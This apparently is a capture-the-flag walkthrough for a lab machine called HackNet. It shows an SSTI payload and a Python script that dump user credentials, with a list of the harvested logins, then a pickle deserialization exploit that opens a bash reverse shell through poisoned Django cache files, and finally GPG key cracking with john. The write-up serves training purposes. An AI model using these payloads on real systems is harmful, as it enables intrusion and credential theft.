# Hacknet Writeup

> Imported from `/mnt/hgfs/CTF/HTB/HackNet-WriteUp.pdf`
> Category: `web`

## Page 1

HackNet - Walkthrough
           Difficulty Medium
           Port Scanning

              ┌──(anonymous    ㉿Hostname)-[~/Documents/htb/machines/hacknet]
              └─$ rustscan -a 10.10.11.85 -t 2000 --ulimit 5000 -- -sV
              .----. .-. .-. .----..---. .----. .---. .--. .-. .-.
              | {} }| { } |{ {__ {_ _}{ {__ / ___} / {} \ | `| |
              | .-. \| {_} |.-._} } | | .-._} }\ }/ /\ \| |\ |
              `-' `-'`-----'`----' `-' `----' `---' `-' `-'`-' `-'
              The Modern Day Port Scanner.
              ________________________________________
              : http://discord.skerritt.blog          :
              : https://github.com/RustScan/RustScan :
               --------------------------------------
              0day was here ♥

              [~] The config file is expected to be at "/home/anonymous/.rustscan.toml"
              [~] Automatically increasing ulimit value to 5000.
              Open 10.10.11.85:22
              Open 10.10.11.85:80
              [~] Starting Script(s)
              [>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -sV" on ip 10.10.
              11.85
              Depending on the complexity of the script, results may take some time to app
              ear.
              [~] Starting Nmap 7.95 ( https://nmap.org ) at 2025-09-14 14:36 +05
              NSE: Loaded 47 scripts for scanning.
              Initiating Ping Scan at 14:36
              Scanning 10.10.11.85 [4 ports]
              Completed Ping Scan at 14:36, 0.24s elapsed (1 total hosts)
              Initiating SYN Stealth Scan at 14:36
              Scanning hacknet.htb (10.10.11.85) [2 ports]
              Discovered open port 80/tcp on 10.10.11.85
              Discovered open port 22/tcp on 10.10.11.85
              Completed SYN Stealth Scan at 14:36, 0.24s elapsed (2 total ports)
              Initiating Service scan at 14:36
              Scanning 2 services on hacknet.htb (10.10.11.85)
              Completed Service scan at 14:36, 6.44s elapsed (2 services on 1 host)
              NSE: Script scanning 10.10.11.85.
              NSE: Starting runlevel 1 (of 2) scan.
              Initiating NSE at 14:36
              Completed NSE at 14:36, 2.71s elapsed




HackNet - Walkthrough                                                                             1

## Page 2

NSE: Starting runlevel 2 (of 2) scan.
              Initiating NSE at 14:36
              Completed NSE at 14:36, 1.17s elapsed
              Nmap scan report for hacknet.htb (10.10.11.85)
              Host is up, received reset ttl 63 (0.21s latency).
              Scanned at 2025-09-14 14:36:15 +05 for 10s


              PORT STATE SERVICE REASON         VERSION
              22/tcp open ssh syn-ack ttl 63 OpenSSH 9.2p1 Debian 2+deb12u7 (protoco
              l 2.0)
              80/tcp open http syn-ack ttl 63 nginx 1.22.1
              Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

              Read data files from: /usr/share/nmap
              Service detection performed. Please report any incorrect results at https://nm
              ap.org/submit/ .
              Nmap done: 1 IP address (1 host up) scanned in 11.10 seconds
                   Raw packets sent: 6 (240B) | Rcvd: 3 (128B)

           Nothing interesting




           Subdomain Fuzzing

                                    ㉿
              ┌──(anonymous Hostname)-[~/Documents/htb/machines/hacknet]
              └─$ ffuf -u http://hacknet.htb -H "Host: FUZZ.hacknet.htb" -w /usr/share/secl
              ists/Discovery/DNS/subdomains-top1million-110000.txt -ac

                     /'___\ /'___\           /'___\
                    /\ \__/ /\ \__/ __ __ /\ \__/
                    \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
                     \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
                      \ \_\ \ \_\ \ \____/ \ \_\
                        \/_/   \/_/ \/___/    \/_/

                  v2.1.0-dev
              ________________________________________________

               :: Method             : GET
               :: URL             : http://hacknet.htb
               :: Wordlist          : FUZZ: /usr/share/seclists/Discovery/DNS/subdomains-top1m
              illion-110000.txt
               :: Header        : Host: FUZZ.hacknet.htb
               :: Follow redirects : false
               :: Calibration    : true
               :: Timeout       : 10
               :: Threads       : 40



HackNet - Walkthrough                                                                            2

## Page 3

:: Matcher      : Response status: 200-299,301,302,307,401,403,405,500
              ________________________________________________

              :: Progress: [114442/114442] :: Job [1/1] :: 101 req/sec :: Duration: [0:12:09] :: E
              rrors: 0 ::

           Nothing interesting




           Browsing Web
           There is file upload and i’ll test it




           File upload not worked after all kind of tests




           SSTI
           I have found ssti in username, put this in your username and like a post and go to
           /likes/<id>

           and you will see users with passwords

              {{users.values}}




HackNet - Walkthrough                                                                                3

## Page 4

I have made this script that extracts all users

              import requests
              import re
              import json
              from bs4 import BeautifulSoup

              BASE_URL = "http://hacknet.htb"
              COOKIES = {
                "sessionid": "your_session_id",
                  "csrftoken": "your_csrf_token",
              }
              HEADERS = {
                "User-Agent": "Mozilla/4.0",
                  "Referer": BASE_URL,
                  "X-CSRFToken": COOKIES["csrftoken"],
              }

              OUTPUT_FILE = "creds.txt"

              def extract_creds_from_html(html):
                  """
                  Extract credentials (email, username, password) from <img title="...">
                  """
                  users = []
                  soup = BeautifulSoup(html, "html.parser")
                  for img in soup.find_all("img"):
                    title = img.get("title")
                        if not title:
                           continue



HackNet - Walkthrough                                                                      4

## Page 5

# look for JSON-like data
                        matches = re.findall(
                            r"'email': '([^']+)', 'username': '([^']+)', 'password': '([^']+)'", title
                        )
                        for email, username, password in matches:
                          users.append((email, username, password))
                 return users



              def save_users(users, seen):
                """
                 Saves new users to file, skips duplicates
                 """
                 new_lines = []
                 for email, username, password in users:
                   key = (email, username)
                        if key not in seen:
                           seen.add(key)
                      new_lines.append(f"{email}:{username}:{password}")
                 if new_lines:
                        with open(OUTPUT_FILE, "a") as f:
                          for line in new_lines:
                              f.write(line + "\n")
                    print(f"[+] Saved {len(new_lines)} new users to {OUTPUT_FILE}")
                 else:
                        print("[-] No new users found in this post.")



              def main():
                 session = requests.Session()
                 session.cookies.update(COOKIES)
                 session.headers.update(HEADERS)

                 seen = set()
                 for post_id in range(1, 31): # up to 30
                   like_url = f"{BASE_URL}/like/{post_id}"
                        likes_url = f"{BASE_URL}/likes/{post_id}"

                        session.get(like_url) # like the post
                        r = session.get(likes_url)


                        creds = extract_creds_from_html(r.text)
                        print(f"[DEBUG] Post {post_id} -> Found {len(creds)} raw matches")
                        save_users(creds, seen)




HackNet - Walkthrough                                                                                    5

## Page 6

if __name__ == "__main__":
                  main()




              hexhunter@ciphermail.com:hexhunter:H3xHunt3r!
              rootbreaker@exploitmail.net:rootbreaker:R00tBr3@ker#
              zero_day@hushmail.com:zero_day:Zer0D@yH@ck
              blackhat_wolf@cypherx.com:blackhat_wolf:Bl@ckW0lfH@ck
              packetpirate@exploitmail.net:packetpirate:P@ck3tP!rat3
              stealth_hawk@exploitmail.net:stealth_hawk:St3@lthH@wk
              whitehat@darkmail.net:whitehat:Wh!t3H@t2024
              virus_viper@securemail.org:virus_viper:V!rusV!p3r2024
              shadowcaster@darkmail.net:shadowcaster:Sh@d0wC@st!
              phreaker@securemail.org:phreaker:Phre@k3rH@ck
              codebreaker@ciphermail.com:codebreaker:C0d3Br3@k!
              shadowmancer@cypherx.com:shadowmancer:Sh@d0wM@ncer
              trojanhorse@securemail.org:trojanhorse:Tr0j@nH0rse!
              brute_force@ciphermail.com:brute_force:BrUt3F0rc3#
              shadowwalker@hushmail.com:shadowwalker:Sh@dowW@lk2024
              cyberghost@darkmail.net:cyberghost:Gh0stH@cker2024
              bytebandit@exploitmail.net:bytebandit:Byt3B@nd!t123
              datadive@darkmail.net:datadive:D@taD1v3r
              darkseeker@darkmail.net:darkseeker:D@rkSeek3r#
              exploit_wizard@hushmail.com:exploit_wizard:Expl01tW!zard
              cryptoraven@securemail.org:cryptoraven:CrYptoR@ven42
              glitch@cypherx.com:glitch:Gl1tchH@ckz
              netninja@hushmail.com:netninja:N3tN1nj@2024



HackNet - Walkthrough                                                    6

## Page 7

deepdive@hacknet.htb:deepdive:D33pD!v3r
              mikey@hacknet.htb:backdoor_bandit:mYd4rks1dEisH3re

           I’ve extracted users and i’ve successfuly connected to user mikey




           Privilege Escalation to Sandy
           We cannot run sudo on mikey and there is another user sandy at home




           I have browsed web then the caches are appeared




           Here is what to do with it



           Run the netcat listener


              nc -lvnp 4422

           this is the python exploit, we need to generate reverse shell payload


              python
              #!/usr/bin/env python3
              import pickle
              import base64

              class Exploit:



HackNet - Walkthrough                                                              7

## Page 8

def __reduce__(self):
                   import os
                     return (os.system, ('bash -c "bash -i >& /dev/tcp/10.10.xx.xx/4422 0>&
              1"',),)


              payload = base64.b64encode(pickle.dumps(Exploit()))
              print(payload.decode())

           We have to send this request with our cookies to create cache files at
            /var/tmp/django_cache/



              curl -H "Cookie: sessionid=your_cookie;csrftoken=your_cookie" http://hackne
              t.htb/explore

           And we have to replace our payload with those cache files that are created


              cd /var/tmp/django_cache
              for i in $(ls *.djcache); do
                rm -f $i
                echo 'generated_payload' | base64 -d > $i
                chmod 777 $i
              done


           After that we have to send this request to trigger reverse shell

              curl -H "Cookie: sessionid=your_cookie;csrftoken=your_cookie" http://hackne
              t.htb/explore




           Privilege Escalation to Root
           Found backup files




HackNet - Walkthrough                                                                         8

## Page 9

They are encrypted




           I’ve downloaded some files, the db.sqlite3 was empty) i wasn’t looked at its size.
           So we have backup file and we have to decrypt it



           I found this file

              /home/sandy/.gnupg/private-keys-v1.d/armored_key.asc


           And i downloaded it and cracked it with john


              gpg2john armored_key.asc > hash.txt


              john --format=gpg --wordlist=/usr/share/wordlists/rockyou.txt hash.txt




HackNet - Walkthrough                                                                           9

## Page 10

This is the secret key, we will use it to decrypt the gpg file
           Import it


              gpg --import armored_key.asc


           Decrypt the gpg file

              gpg --decrypt backup02.sql.gpg


           And we can find the root password right here




           And we can login via ssh as root and got root flag

              ssh root@hacknet.htb




HackNet - Walkthrough                                                       10
